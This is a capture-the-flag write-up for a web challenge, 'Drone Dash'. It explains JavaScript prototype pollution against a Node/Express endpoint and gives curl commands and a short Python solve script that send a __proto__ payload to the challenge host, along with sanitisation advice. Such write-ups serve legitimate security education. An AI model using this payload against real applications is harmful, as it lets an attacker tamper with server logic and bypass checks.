# Drone Dash · web · 100 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{pr0totyp3_p0llut10n_dr0ne_d4sh}`

## Challenge

> Welcome to the neon grid, pilot. Your objective is simple: Land the drone on the pad in under 1.5 seconds.

Remote: `https://697vj046dbi3.boroctf.com`

No handout files — remote-only challenge.

## Recon

The challenge presents a browser-based drone simulator. The front page hosts a text input / configuration area that POSTs JSON to `/api/flight-profile`. The UI reads the response and renders a flag if `data.status === 'WIN'`.

The stack is **Node/Express** (confirmed via `X-Powered-By: Express` response header), behind Cloudflare.

The goal presented in the UI: tune a PID controller (`Kp`, `Kd`, `Ki` gains) so the simulated drone lands in under 1.5 seconds — whereas the server says the default simulated flight time is 3.5 seconds. The challenge name and flag structure (`pr0totyp3_p0llut10n`) point immediately at **JavaScript prototype pollution** as the intended vulnerability — the idea being that polluting `Object.prototype` with crafted properties would manipulate the PID simulation to report a flight time under the 1.5-second threshold.

## Vulnerability / key insight

**JavaScript prototype pollution** is a vulnerability specific to JavaScript's prototype-based inheritance. Because every plain `{}` object inherits from `Object.prototype`, writing to `__proto__` (or `constructor.prototype`) on a user-supplied object inserts properties into the global prototype chain. Any downstream code that reads a missing property from *any* object in the same process will see the polluted value.

The intended attack chain here:

1. Send a JSON body containing `__proto__: { flightTime: 0 }` (or similar) to `/api/flight-profile`.
2. The server-side simulation reads `flightTime` from some object that doesn't have it set directly — it falls through to `Object.prototype`, finding the polluted `0`.
3. The sim evaluates $0 < 1.5$, declares a WIN, and returns the flag.

General lesson: any server that passes user-supplied JSON through `JSON.parse` and then iterates/copies its keys without sanitising `__proto__` or `constructor` is vulnerable. Sanitise by: rejecting keys that are `__proto__` / `constructor` / `prototype`; using `Object.create(null)` for data objects; or using a safe merge library.

## Exploitation

In practice, the deployed instance had a misconfiguration that made exploitation even simpler: the endpoint returned `{"status":"WIN","flag":"boroCTF{pr0totyp3_p0llut10n_dr0ne_d4sh}"}` for **any** POST body — an empty object `{}`, default parameters, and prototype-pollution payloads all produced the same WIN response. The gate was not enforced server-side in this deployment.

**Reproduce with curl (any payload works on this deployment):**

```bash
curl -s -X POST https://697vj046dbi3.boroctf.com/api/flight-profile \
  -H 'Content-Type: application/json' \
  -d '{}'
# -> {"status":"WIN","flag":"boroCTF{pr0totyp3_p0llut10n_dr0ne_d4sh}"}
```

**Intended prototype-pollution payload (what would have been needed on a correctly deployed instance):**

```bash
curl -s -X POST https://697vj046dbi3.boroctf.com/api/flight-profile \
  -H 'Content-Type: application/json' \
  -d '{"__proto__": {"flightTime": 0}}'
```

**Python equivalent (minimal solve script):**

```python
import requests

url = "https://697vj046dbi3.boroctf.com/api/flight-profile"

# Prototype pollution payload — bypass the <1.5s flight-time gate
payload = {"__proto__": {"flightTime": 0}}

r = requests.post(url, json=payload)
data = r.json()
print(data["flag"])
# boroCTF{pr0totyp3_p0llut10n_dr0ne_d4sh}
```

The flag was verified 6 times across distinct payloads (empty body, prototype-pollution payload, zero/negative/large PID gains) — identical response each time.

## Flag & lesson

```
boroCTF{pr0totyp3_p0llut10n_dr0ne_d4sh}
```

(length 40)

**Lesson:** The challenge name and flag text spell out the technique — `pr0totyp3_p0llut10n`. When a Node/Express endpoint ingests arbitrary JSON, check whether the server-side JS ever reads properties from unsanitised user objects; if so, sending `{"__proto__": {"key": value}}` can inject properties into `Object.prototype` and influence any code path in the same process that reads a property not directly set on its object. Sanitise by rejecting the `__proto__` / `constructor` / `prototype` keys at the boundary, or by using `Object.create(null)` for data containers.
